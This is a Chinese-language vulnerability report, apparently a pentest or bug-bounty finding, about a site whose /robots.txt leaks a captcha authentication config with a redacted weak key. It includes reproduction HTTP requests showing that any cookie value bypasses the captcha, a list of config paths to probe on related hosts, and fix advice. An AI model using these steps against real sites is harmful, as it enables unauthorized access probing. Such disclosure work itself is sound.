# VIVERE 系 /app/ 站点 /robots.txt 被映射为鉴权配置模板 —— 匿名明文泄露密钥与 captcha 校验配置

## 漏洞概述

`https://<host>/robots.txt` 被应用（VIVERE 前端的鉴权拦截器 / alias 映射）错误地当作其配置模板返回，
**匿名、无需任何 cookie** 即可读到明文 XML。内容是服务端 captcha/鉴权配置：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<config>
    <autenticacao>
        <validar-token>true</validar-token>
        <chave-criptografia><REDACTED></chave-criptografia>
        <token-cookie-name>TokenCaptcha<品牌短名></token-cookie-name>
        <tempo-vida-token>86400</tempo-vida-token> <!-- em segundos -->
    </autenticacao>
    <tratamento-erro>
        <url-redirecionamento>https://captcha.<域>/wcap/acesso.jsp?destinationLink=https://<host>/app/</url-redirecionamento>
    </tratamento-erro>
    <redirect>
        <sistema>https://<host></sistema>
    </redirect>
</config>
```

> 注：`chave-criptografia` 原值为字面量/示例级密钥（极短、非随机，形同 `teste`），入库已脱敏。
> 该值本身就是缺陷：生产环境用了示例密钥，强度可忽略。

## 影响与危害

1. **加密密钥泄露**：`chave-criptografia` 是 captcha token 的加解密/签名材料，且为字面量示例级密钥 —— 强度极低。
2. **校验语义泄露**：`validar-token=true` + `token-cookie-name=<cookie 名>` 直接告诉攻击者用哪个 cookie、什么语义；
   配合实测「任意值（1/x/密钥字符串）cookie 均被接受」，印证服务端并不真正校验 token 值或其 MAC。
3. **内部结构暴露**：错误处理重定向（`captcha.<域>/wcap/acesso.jsp`）与系统域名一并泄露，便于构造绕过与社工链路。
4. **危害上限**：只作用于认证前门面的 captcha 校验；登录态业务鉴权独立生效
   （`LOGIN:Login->painelGerente` 仍返回 `/app/expired.html`），**不含登录态或数据访问能力** → low。
   核心价值是作为同主机 captcha 绕过（cookie 布尔存在性缺陷）的根因证据与入口。

## 复现步骤

1. 匿名取配置（无 cookie）：
```
GET /robots.txt HTTP/1.1
Host: <host>
User-Agent: curl/7.81.0
```
→ `200`，正文为上面的 `<config>` XML（非合法 robots.txt）。

2. 对照证明配置真实生效：
```
GET /app/loginLDAP.html                      # 不带 cookie → 302 Location: https://captcha.<域>/wcap/acesso.jsp?destinationLink=...
GET /app/loginLDAP.html
Cookie: TokenCaptcha<品牌短名>=1              # → 200，完整登录页（本例 9513B）
```
值 `1` / `x` / 泄露的密钥字符串 三种结果完全一致 → 服务端只判「是否携带该 cookie」。

3. 阴性对照（定危害边界）：
```
POST /app/common/callService.do?name=LOGIN:Login->painelGerente HTTP/1.1
Host: <host>
Cookie: TokenCaptcha<品牌短名>=1
Content-Type: text/xml

<?xml version="1.0" encoding="ISO-8859-1"?><request><group type="group"><row><tipo><![CDATA[loadPage]]></tipo></row></group></request>
```
→ `200` `<response type="block"><redirect type="group"><row><location>/app/expired.html</location></row></redirect></response>`
→ 泄露/绕过只作用于 captcha 前门面，不构成登录态绕过。

## 侦察扩展

同主机 `/robots.txt` 附近的静态/配置名一并探（同形态 200 + XML/JSON 都收）：
`robots.txt sitemap.xml web.config .htaccess config.xml parametros.xml config.json`。
同族站点常见「只在一个子域上错配」，可绕同框架其它主机逐个试。

## 修复建议

1. 恢复真正的 `robots.txt` 静态文件，鉴权配置模板移出 Web 可访问路径（不放 web 根、不做 alias 映射）。
2. 立即轮换 captcha 加密密钥，禁止字面量/示例密钥，改为配置中心注入的高熵密钥。
3. 服务端对 captcha cookie 做真实 HMAC/签名校验，杜绝「只判 cookie 存在性」。
4. 全局排查同框架其它站点是否存在同样的 `/robots.txt` → 配置模板映射。